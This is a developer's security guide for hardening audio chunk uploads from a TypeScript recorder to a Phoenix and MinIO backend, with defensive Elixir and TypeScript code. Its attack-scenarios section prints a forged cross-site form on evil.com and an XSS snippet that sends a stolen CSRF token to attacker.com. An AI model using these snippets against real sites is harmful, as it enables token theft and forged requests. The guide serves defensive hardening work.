# MinIO Upload Security - Implementation Guide

**Date:** 2025-10-14
**Context:** Audio chunk uploads from TypeScript recorder to Phoenix backend
**Storage:** MinIO (S3-compatible)

---

## Table of Contents

1. [Current Architecture](#current-architecture)
2. [Security Assessment](#security-assessment)
3. [Priority 1: Critical Security Fixes](#priority-1-critical-security-fixes)
4. [Priority 2: Robustness Improvements](#priority-2-robustness-improvements)
5. [Priority 3: Optional Optimizations](#priority-3-optional-optimizations)
6. [Attack Scenarios & Mitigations](#attack-scenarios--mitigations)
7. [Testing Checklist](#testing-checklist)

---

## Current Architecture

### Flow
```
TypeScript (recorder.ts)
  ↓ fetch() POST multipart/form-data
ChunkController (/api/chunks/upload)
  ↓ validate + upload
MinIO (roda-audio bucket)
  ↓ store: org_id/project_id/conversation_id/chunk_timestamp.webm
TranscribeWorker (Oban)
  ↓ transcribe with Whisper API
PostgreSQL (chunks table)
```

### Current Implementation

**Frontend:**
```typescript
// recorder.ts
async uploadChunk(blob) {
  const formData = new FormData();
  formData.append("chunk", blob, filename);
  formData.append("conversation_id", this.conversation.id);

  const response = await fetch("/api/chunks/upload", {
    method: "POST",
    body: formData
  });
}
```

**Backend:**
```elixir
# router.ex
scope "/api", RodaWeb do
  pipe_through [:api, :fetch_session, :protect_from_forgery]
  post "/chunks/upload", ChunkController, :create
end

# chunk_controller.ex
def create(conn, %{"chunk" => chunk, "conversation_id" => conversation_id}) do
  current_user = conn.assigns.current_user
  # TODO: validate authorization
  # TODO: upload to MinIO
end
```

---

## Security Assessment

### ✅ What's Good
- Using CSRF protection via Phoenix `protect_from_forgery`
- Session-based authentication (cookies)
- MinIO self-hosted (data sovereignty)

### ⚠️ What's Missing
1. **CSRF token not sent from frontend** → fetch() doesn't include token
2. **No Origin header validation** → vulnerable to cross-origin attacks
3. **No rate limiting** → DoS possible
4. **No per-chunk uniqueness** → replay attacks possible
5. **Session cookie not hardened** → missing SameSite/Secure flags
6. **No CSP headers** → XSS risks

---

## Priority 1: Critical Security Fixes

### 1.1 Session Cookie Hardening

**File:** `config/config.exs`

```elixir
config :roda, RodaWeb.Endpoint,
  url: [host: "localhost"],
  adapter: Phoenix.Endpoint.Cowboy2Adapter,
  render_errors: [view: RodaWeb.ErrorView, accepts: ~w(html json), layout: false],
  pubsub_server: Roda.PubSub,
  live_view: [signing_salt: "YOUR_SIGNING_SALT"],
  session_options: [
    store: :cookie,
    key: "_roda_key",
    signing_salt: "YOUR_SESSION_SALT",
    same_site: "Lax",        # ← ADD: Prevents CSRF via cross-site requests
    secure: true,            # ← ADD: HTTPS only (disable in dev if no HTTPS)
    http_only: true,         # ← ADD: Prevents JS access to cookie
    max_age: 24 * 60 * 60    # ← OPTIONAL: 24h session
  ]
```

**For development (without HTTPS):**
```elixir
# config/dev.exs
config :roda, RodaWeb.Endpoint,
  session_options: [
    store: :cookie,
    key: "_roda_key",
    signing_salt: "dev_salt",
    same_site: "Lax",
    secure: false,  # ← Allow HTTP in dev only
    http_only: true
  ]
```

**Impact:** Prevents most CSRF attacks and cookie theft.

---

### 1.2 Add CSRF Token to fetch()

**File:** `assets/js/hooks/recorder.ts`

```typescript
async uploadChunk(blob) {
  const formData = new FormData();
  const filename = `chunk-${Date.now()}.${this.getExtension()}`;

  formData.append("chunk", blob, filename);
  formData.append("timestamp", new Date().toISOString());
  formData.append("conversation_id", this.conversation.id);

  // ← ADD: Get CSRF token from meta tag
  const csrfToken = document
    .querySelector("meta[name='csrf-token']")
    ?.getAttribute("content");

  try {
    const response = await fetch("/api/chunks/upload", {
      method: "POST",
      body: formData,
      headers: {
        "x-csrf-token": csrfToken  // ← ADD: Send CSRF token
      }
    });

    if (response.ok) {
      const data = await response.json();
      this.pushEvent("chunk_uploaded", { path: data.path });
    } else {
      this.pushEvent("chunk_upload_error", { status: response.status });
    }
  } catch (error) {
    this.pushEvent("chunk_upload_error", { error: error.message });
  }
}
```

**Verify meta tag exists in layout:**

**File:** `lib/roda_web/templates/layout/app.html.heex`

```heex
<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="utf-8"/>
    <meta name="viewport" content="width=device-width, initial-scale=1"/>
    <meta name="csrf-token" content={get_csrf_token()} />  <!-- ← VERIFY THIS EXISTS -->
    <%= csrf_meta_tag() %>
    <!-- ... -->
  </head>
```

---

### 1.3 Origin Header Validation

**File:** `lib/roda_web/controllers/chunk_controller.ex`

```elixir
defmodule RodaWeb.ChunkController do
  use RodaWeb, :controller

  def create(conn, %{"chunk" => chunk, "conversation_id" => conversation_id} = params) do
    with :ok <- validate_origin(conn),
         :ok <- validate_file(chunk),
         {:ok, conversation} <- get_authorized_conversation(conn, conversation_id),
         {:ok, minio_path} <- upload_to_minio(conversation, chunk),
         {:ok, db_chunk} <- create_chunk_record(conversation, minio_path, params) do

      # Trigger transcription worker
      %{chunk_id: db_chunk.id}
      |> Roda.Workers.TranscribeWorker.new()
      |> Oban.insert()

      json(conn, %{ok: true, chunk_id: db_chunk.id, path: minio_path})
    else
      {:error, :invalid_origin} ->
        conn |> put_status(:forbidden) |> json(%{error: "Invalid origin"})

      {:error, :invalid_file} ->
        conn |> put_status(:unprocessable_entity) |> json(%{error: "Invalid file"})

      {:error, :unauthorized} ->
        conn |> put_status(:forbidden) |> json(%{error: "Unauthorized"})

      {:error, reason} ->
        conn |> put_status(:internal_server_error) |> json(%{error: to_string(reason)})
    end
  end

  # Validate Origin header matches expected domain
  defp validate_origin(conn) do
    origin = get_req_header(conn, "origin") |> List.first()
    expected_origin = RodaWeb.Endpoint.url()  # e.g., "https://app.roda.com"

    cond do
      # Origin matches expected
      origin == expected_origin -> :ok

      # Development: allow localhost variations
      origin && String.contains?(origin, "localhost") &&
        Mix.env() == :dev -> :ok

      # Fallback: check Referer header
      origin == nil ->
        referer = get_req_header(conn, "referer") |> List.first()
        if referer && String.starts_with?(referer, expected_origin) do
          :ok
        else
          {:error, :invalid_origin}
        end

      # Reject
      true -> {:error, :invalid_origin}
    end
  end

  # Validate file size and type
  defp validate_file(%Plug.Upload{} = file) do
    cond do
      file.size > 10_000_000 ->  # 10MB max
        {:error, :invalid_file}

      file.content_type not in ["audio/webm", "audio/wav", "video/mp4"] ->
        {:error, :invalid_file}

      Path.extname(file.filename) not in [".webm", ".wav", ".mp4"] ->
        {:error, :invalid_file}

      true -> :ok
    end
  end

  # Get conversation and verify user has access
  defp get_authorized_conversation(conn, conversation_id) do
    current_user = conn.assigns.current_user

    conversation =
      Roda.Conversations.get_conversation!(conversation_id)
      |> Roda.Repo.preload([project: :organization])

    # Verify user belongs to organization
    if conversation.project.organization_id == current_user.current_organization_id do
      {:ok, conversation}
    else
      {:error, :unauthorized}
    end
  end

  # Upload to MinIO with proper path
  defp upload_to_minio(conversation, file) do
    org_id = conversation.project.organization.id
    project_id = conversation.project.id
    conv_id = conversation.id

    timestamp = DateTime.utc_now() |> DateTime.to_unix(:millisecond)
    random = :crypto.strong_rand_bytes(4) |> Base.encode16(case: :lower)
    extension = Path.extname(file.filename)

    key = "#{org_id}/#{project_id}/#{conv_id}/chunk_#{timestamp}_#{random}#{extension}"

    case Roda.Minio.upload("roda-audio", key, file.path) do
      {:ok, _} -> {:ok, key}
      error -> error
    end
  end

  # Create chunk record in DB
  defp create_chunk_record(conversation, minio_path, params) do
    attrs = %{
      conversation_id: conversation.id,
      audio_url: minio_path,
      position: get_next_position(conversation.id),
      timestamp: params["timestamp"]
    }

    Roda.Conversations.create_chunk(attrs)
  end

  defp get_next_position(conversation_id) do
    Roda.Repo.one(
      from c in Roda.Conversations.Chunk,
      where: c.conversation_id == ^conversation_id,
      select: count(c.id)
    )
  end
end
```

---

## Priority 2: Robustness Improvements

### 2.1 Per-Chunk Uniqueness (Prevent Replay Attacks)

**Migration:** `priv/repo/migrations/YYYYMMDDHHMMSS_add_chunk_seq_and_checksum.exs`

```elixir
defmodule Roda.Repo.Migrations.AddChunkSeqAndChecksum do
  use Ecto.Migration

  def change do
    alter table(:chunks) do
      add :chunk_seq, :integer, null: false, default: 0
      add :checksum, :string  # SHA256 hex
    end

    # Unique constraint: one chunk per seq per conversation
    create unique_index(:chunks, [:conversation_id, :chunk_seq],
      name: :chunks_conversation_seq_unique)

    create index(:chunks, [:checksum])
  end
end
```

**Schema Update:** `lib/roda/conversations/chunk.ex`

```elixir
defmodule Roda.Conversations.Chunk do
  use Ecto.Schema
  import Ecto.Changeset

  schema "chunks" do
    field :audio_url, :string
    field :position, :integer
    field :timestamp, :utc_datetime
    field :chunk_seq, :integer        # ← ADD
    field :checksum, :string          # ← ADD
    field :transcript, :string

    belongs_to :conversation, Roda.Conversations.Conversation

    timestamps()
  end

  def changeset(chunk, attrs) do
    chunk
    |> cast(attrs, [:audio_url, :position, :timestamp, :chunk_seq, :checksum, :conversation_id])
    |> validate_required([:audio_url, :conversation_id, :chunk_seq])
    |> unique_constraint([:conversation_id, :chunk_seq],
         name: :chunks_conversation_seq_unique)
  end
end
```

**Frontend Update:** `assets/js/hooks/recorder.ts`

```typescript
export const Recorder = {
  mounted() {
    this.mediaRecorder = null;
    this.stream = null;
    this.isPaused = false;
    this.conversation = null;
    this.chunkSeq = 0;  // ← ADD: Track chunk sequence

    // ...
  },

  async startRecording(conversation: Conversation) {
    this.conversation = conversation;
    this.chunkSeq = 0;  // ← RESET on start
    // ...
  },

  async uploadChunk(blob) {
    const formData = new FormData();
    const filename = `chunk-${Date.now()}.${this.getExtension()}`;

    formData.append("chunk", blob, filename);
    formData.append("timestamp", new Date().toISOString());
    formData.append("conversation_id", this.conversation.id);
    formData.append("seq", this.chunkSeq.toString());  // ← ADD

    const csrfToken = document
      .querySelector("meta[name='csrf-token']")
      ?.getAttribute("content");

    try {
      const response = await fetch("/api/chunks/upload", {
        method: "POST",
        body: formData,
        headers: {
          "x-csrf-token": csrfToken
        }
      });

      if (response.ok) {
        this.chunkSeq++;  // ← INCREMENT after success
        const data = await response.json();
        this.pushEvent("chunk_uploaded", { path: data.path, seq: this.chunkSeq - 1 });
      } else {
        this.pushEvent("chunk_upload_error", { status: response.status });
      }
    } catch (error) {
      this.pushEvent("chunk_upload_error", { error: error.message });
    }
  }
};
```

**Backend Update:** `lib/roda_web/controllers/chunk_controller.ex`

```elixir
defp create_chunk_record(conversation, minio_path, params) do
  # Compute checksum
  checksum = compute_sha256(params["chunk"].path)

  attrs = %{
    conversation_id: conversation.id,
    audio_url: minio_path,
    chunk_seq: String.to_integer(params["seq"]),  # ← ADD
    checksum: checksum,                           # ← ADD
    timestamp: params["timestamp"]
  }

  # Try to insert; if duplicate seq, return existing (idempotent)
  case Roda.Conversations.create_chunk(attrs) do
    {:ok, chunk} -> {:ok, chunk}

    {:error, %Ecto.Changeset{errors: [chunk_seq: {"has already been taken", _}]}} ->
      # Idempotent: chunk already exists, return it
      existing = Roda.Repo.get_by!(Roda.Conversations.Chunk,
        conversation_id: conversation.id,
        chunk_seq: attrs.chunk_seq
      )
      {:ok, existing}

    error -> error
  end
end

defp compute_sha256(file_path) do
  File.stream!(file_path, [], 2048)
  |> Enum.reduce(:crypto.hash_init(:sha256), fn chunk, acc ->
    :crypto.hash_update(acc, chunk)
  end)
  |> :crypto.hash_final()
  |> Base.encode16(case: :lower)
end
```

---

### 2.2 Rate Limiting

**Add dependency:** `mix.exs`

```elixir
defp deps do
  [
    # ...
    {:hammer, "~> 6.0"}
  ]
end
```

Run: `mix deps.get`

**Configure:** `config/config.exs`

```elixir
config :hammer,
  backend: {Hammer.Backend.ETS,
    [expiry_ms: 60_000 * 60,  # 1 hour
     cleanup_interval_ms: 60_000 * 10]}  # 10 minutes
```

**Add plug:** `lib/roda_web/controllers/chunk_controller.ex`

```elixir
defmodule RodaWeb.ChunkController do
  use RodaWeb, :controller

  plug :rate_limit when action in [:create]

  def create(conn, params) do
    # ... existing code
  end

  defp rate_limit(conn, _opts) do
    user_id = conn.assigns.current_user.id
    bucket_key = "upload:#{user_id}"

    # Allow 100 uploads per minute per user
    case Hammer.check_rate(bucket_key, 60_000, 100) do
      {:allow, _count} ->
        conn

      {:deny, limit} ->
        conn
        |> put_status(:too_many_requests)
        |> json(%{error: "Rate limit exceeded. Max #{limit} uploads per minute."})
        |> halt()
    end
  end
end
```

**Alternative: Per-IP rate limiting** (use if no auth):

```elixir
defp rate_limit(conn, _opts) do
  ip = conn.remote_ip |> Tuple.to_list() |> Enum.join(".")
  bucket_key = "upload:ip:#{ip}"

  case Hammer.check_rate(bucket_key, 60_000, 50) do
    {:allow, _count} -> conn
    {:deny, _} ->
      conn
      |> put_status(:too_many_requests)
      |> json(%{error: "Too many requests"})
      |> halt()
  end
end
```

---

## Priority 3: Optional Optimizations

### 3.1 Presigned URLs (Advanced - Reduces Server Load)

**Benefit:** Client uploads directly to MinIO, bypassing Phoenix. Reduces bandwidth and latency.

**Flow:**
```
1. Client → POST /api/chunks/presign
          → Phoenix validates auth + conversation ownership
          → Returns presigned PUT URL (TTL 60s)

2. Client → PUT https://minio/bucket/key?signature=...
          → MinIO accepts upload (direct)

3. Client → POST /api/chunks/complete
          → Phoenix records metadata in DB
```

**Implementation:**

Add dependency: `mix.exs`
```elixir
{:ex_aws, "~> 2.5"},
{:ex_aws_s3, "~> 2.4"},
{:hackney, "~> 1.18"},
{:sweet_xml, "~> 0.7"}
```

**Configure:** `config/config.exs`
```elixir
config :ex_aws,
  access_key_id: System.get_env("MINIO_ACCESS_KEY"),
  secret_access_key: System.get_env("MINIO_SECRET_KEY"),
  region: "us-east-1"

config :ex_aws, :s3,
  scheme: "http://",
  host: "localhost",
  port: 9000
```

**Controller:** `lib/roda_web/controllers/chunk_controller.ex`

```elixir
def presign(conn, %{"conversation_id" => conversation_id, "seq" => seq}) do
  with :ok <- validate_origin(conn),
       {:ok, conversation} <- get_authorized_conversation(conn, conversation_id) do

    org_id = conversation.project.organization.id
    project_id = conversation.project.id

    timestamp = DateTime.utc_now() |> DateTime.to_unix(:millisecond)
    random = :crypto.strong_rand_bytes(4) |> Base.encode16(case: :lower)

    key = "#{org_id}/#{project_id}/#{conversation_id}/chunk_#{seq}_#{timestamp}_#{random}.webm"

    # Generate presigned URL (valid 60 seconds)
    {:ok, presigned_url} = ExAws.S3.presigned_url(
      ExAws.Config.new(:s3),
      :put,
      "roda-audio",
      key,
      expires_in: 60,
      virtual_host: false
    )

    upload_id = Ecto.UUID.generate()

    json(conn, %{
      upload_url: presigned_url,
      upload_id: upload_id,
      key: key
    })
  end
end

def complete(conn, %{"upload_id" => upload_id, "key" => key, "conversation_id" => conversation_id, "seq" => seq}) do
  with {:ok, conversation} <- get_authorized_conversation(conn, conversation_id),
       :ok <- verify_object_exists(key) do

    # Create chunk record
    attrs = %{
      conversation_id: conversation.id,
      audio_url: key,
      chunk_seq: String.to_integer(seq),
      timestamp: DateTime.utc_now()
    }

    {:ok, chunk} = Roda.Conversations.create_chunk(attrs)

    # Trigger transcription
    %{chunk_id: chunk.id}
    |> Roda.Workers.TranscribeWorker.new()
    |> Oban.insert()

    json(conn, %{ok: true, chunk_id: chunk.id})
  end
end

defp verify_object_exists(key) do
  case ExAws.S3.head_object("roda-audio", key) |> ExAws.request() do
    {:ok, _} -> :ok
    _ -> {:error, :object_not_found}
  end
end
```

**Router update:** `lib/roda_web/router.ex`
```elixir
scope "/api", RodaWeb do
  pipe_through [:api, :require_authenticated_user]

  post "/chunks/presign", ChunkController, :presign
  post "/chunks/complete", ChunkController, :complete
end
```

**Frontend update:** `assets/js/hooks/recorder.ts`

```typescript
async uploadChunk(blob) {
  const csrfToken = document
    .querySelector("meta[name='csrf-token']")
    ?.getAttribute("content");

  try {
    // 1. Get presigned URL
    const presignResponse = await fetch("/api/chunks/presign", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "x-csrf-token": csrfToken
      },
      body: JSON.stringify({
        conversation_id: this.conversation.id,
        seq: this.chunkSeq
      })
    });

    if (!presignResponse.ok) {
      throw new Error("Failed to get presigned URL");
    }

    const { upload_url, upload_id, key } = await presignResponse.json();

    // 2. Upload directly to MinIO
    const uploadResponse = await fetch(upload_url, {
      method: "PUT",
      body: blob,
      headers: {
        "Content-Type": "audio/webm"
      }
    });

    if (!uploadResponse.ok) {
      throw new Error("Failed to upload to MinIO");
    }

    // 3. Complete upload (notify backend)
    const completeResponse = await fetch("/api/chunks/complete", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "x-csrf-token": csrfToken
      },
      body: JSON.stringify({
        upload_id,
        key,
        conversation_id: this.conversation.id,
        seq: this.chunkSeq
      })
    });

    if (completeResponse.ok) {
      this.chunkSeq++;
      this.pushEvent("chunk_uploaded", { path: key, seq: this.chunkSeq - 1 });
    } else {
      throw new Error("Failed to complete upload");
    }
  } catch (error) {
    this.pushEvent("chunk_upload_error", { error: error.message });
  }
}
```

---

### 3.2 CSP Headers (Anti-XSS)

**File:** `lib/roda_web/router.ex`

```elixir
pipeline :browser do
  plug :accepts, ["html"]
  plug :fetch_session
  plug :fetch_live_flash
  plug :put_root_layout, {RodaWeb.LayoutView, :root}
  plug :protect_from_forgery
  plug :put_secure_browser_headers, %{
    "content-security-policy" => csp_policy()
  }
end

defp csp_policy do
  """
  default-src 'self';
  script-src 'self' 'unsafe-inline' 'unsafe-eval';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: https:;
  font-src 'self' data:;
  connect-src 'self' ws://localhost:* wss://localhost:*;
  media-src 'self' blob:;
  """
  |> String.replace("\n", " ")
  |> String.trim()
end
```

**Production CSP (stricter):**
```elixir
defp csp_policy do
  if Mix.env() == :prod do
    """
    default-src 'self';
    script-src 'self';
    style-src 'self';
    img-src 'self' https:;
    connect-src 'self' wss://yourapp.com;
    media-src 'self' blob:;
    """
  else
    # Dev: more permissive
    "default-src 'self' 'unsafe-inline' 'unsafe-eval'; connect-src 'self' ws: wss:;"
  end
end
```

---

## Attack Scenarios & Mitigations

### 1. CSRF Attack

**Scenario:**
Attacker creates `evil.com` with:
```html
<form action="https://yourapp.com/api/chunks/upload" method="POST">
  <input name="chunk" value="malicious.webm">
  <input name="conversation_id" value="victim-conv-123">
</form>
<script>document.forms[0].submit()</script>
```

**Mitigations:**
- ✅ CSRF token validation (token not readable by `evil.com` due to Same-Origin Policy)
- ✅ Origin header check (rejects if origin ≠ expected)
- ✅ SameSite=Lax cookie (browser won't send cookie from cross-site form submit)

---

### 2. XSS → CSRF Token Theft

**Scenario:**
Attacker injects JS:
```javascript
const token = document.querySelector("meta[name='csrf-token']").content;
fetch("https://attacker.com/exfil?token=" + token);
```

**Mitigations:**
- ✅ CSP headers (blocks inline scripts, restricts domains)
- ✅ Phoenix HTML escaping (prevents injection)
- ⚠️ If XSS succeeds, game is lost (attacker has full access)

**Prevention focus:**
- Audit all user input rendering
- Use `Phoenix.HTML.html_escape/1`
- Enable CSP
- Code review templates

---

### 3. Replay Attack

**Scenario:**
Attacker intercepts valid chunk upload and replays it multiple times.

**Mitigations:**
- ✅ Per-chunk sequence number (`chunk_seq`)
- ✅ Unique constraint in DB (prevents duplicate seq)
- ✅ Checksum validation (detects tampered files)

---

### 4. Subdomain Attack

**Scenario:**
Attacker controls `attacker.yourapp.com` and reads cookies if domain is `.yourapp.com`.

**Mitigations:**
- ✅ Don't use wildcard cookie domain (`.yourapp.com`)
- ✅ Set cookie domain explicitly to `yourapp.com`
- ✅ SameSite=Lax prevents cross-site cookie access

---

### 5. Rate Limit Bypass

**Scenario:**
Attacker uploads thousands of chunks to fill storage.

**Mitigations:**
- ✅ Rate limiting (Hammer: 100 uploads/min per user)
- ✅ File size validation (10MB max per chunk)
- ✅ Monitoring & alerting (detect unusual patterns)

---

### 6. Unauthorized Conversation Access

**Scenario:**
User A tries to upload chunk to User B's conversation.

**Mitigations:**
- ✅ `get_authorized_conversation` validates ownership
- ✅ Check `current_user.organization_id == conversation.organization_id`

---

## Testing Checklist

### Security Tests

- [ ] **CSRF Protection**
  - [ ] Upload without CSRF token → 403 Forbidden
  - [ ] Upload with invalid token → 403 Forbidden
  - [ ] Upload with valid token → 200 OK

- [ ] **Origin Validation**
  - [ ] Upload from `evil.com` → 403 Forbidden
  - [ ] Upload from correct domain → 200 OK
  - [ ] Upload with no Origin but valid Referer → 200 OK

- [ ] **Authorization**
  - [ ] Upload to own conversation → 200 OK
  - [ ] Upload to another user's conversation → 403 Forbidden
  - [ ] Upload without authentication → 401 Unauthorized

- [ ] **Rate Limiting**
  - [ ] Upload 100 chunks → All succeed
  - [ ] Upload 101st chunk within 1 minute → 429 Too Many Requests
  - [ ] Wait 1 minute, upload again → 200 OK

- [ ] **File Validation**
  - [ ] Upload 15MB file → 422 Unprocessable Entity
  - [ ] Upload `.exe` file → 422 Unprocessable Entity
  - [ ] Upload valid `.webm` → 200 OK

- [ ] **Replay Protection**
  - [ ] Upload chunk seq=0 → 200 OK
  - [ ] Upload same seq=0 again → 200 OK (idempotent, returns existing)
  - [ ] Verify only 1 chunk in DB

### Functional Tests

- [ ] **Upload Flow**
  - [ ] Start recording → chunks uploaded every 30s
  - [ ] Pause → Final chunk uploaded
  - [ ] Resume → New chunks continue from correct seq
  - [ ] Stop → Final chunk uploaded

- [ ] **MinIO Storage**
  - [ ] Verify files stored at correct path: `org/project/conv/chunk_seq_ts_uuid.webm`
  - [ ] Verify files are valid WebM (playable)
  - [ ] Verify checksums match

- [ ] **Database**
  - [ ] Chunks table populated with correct metadata
  - [ ] `chunk_seq` increments correctly
  - [ ] `checksum` matches file SHA256
  - [ ] TranscribeWorker jobs enqueued

---

## Implementation Priority

### Week 1 (Critical)
1. ✅ Configure session cookie security
2. ✅ Add CSRF token to fetch()
3. ✅ Add Origin validation
4. ✅ Test on dev environment

### Week 2 (High)
5. ✅ Add chunk_seq + checksum
6. ✅ Implement rate limiting
7. ✅ File size/type validation
8. ✅ Test security scenarios

### Week 3 (Optional)
9. ⚠️ Implement presigned URLs (if needed for scale)
10. ⚠️ Add CSP headers
11. ⚠️ Production deployment + monitoring

---

## References

- [Phoenix CSRF Protection](https://hexdocs.pm/phoenix/Phoenix.Controller.html#protect_from_forgery/2)
- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [SameSite Cookie Attribute](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite)
- [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [MinIO Security Best Practices](https://min.io/docs/minio/linux/operations/security.html)

---

**Last Updated:** 2025-10-14
**Reviewed By:** Security audit from external LLM
**Status:** Implementation in progress
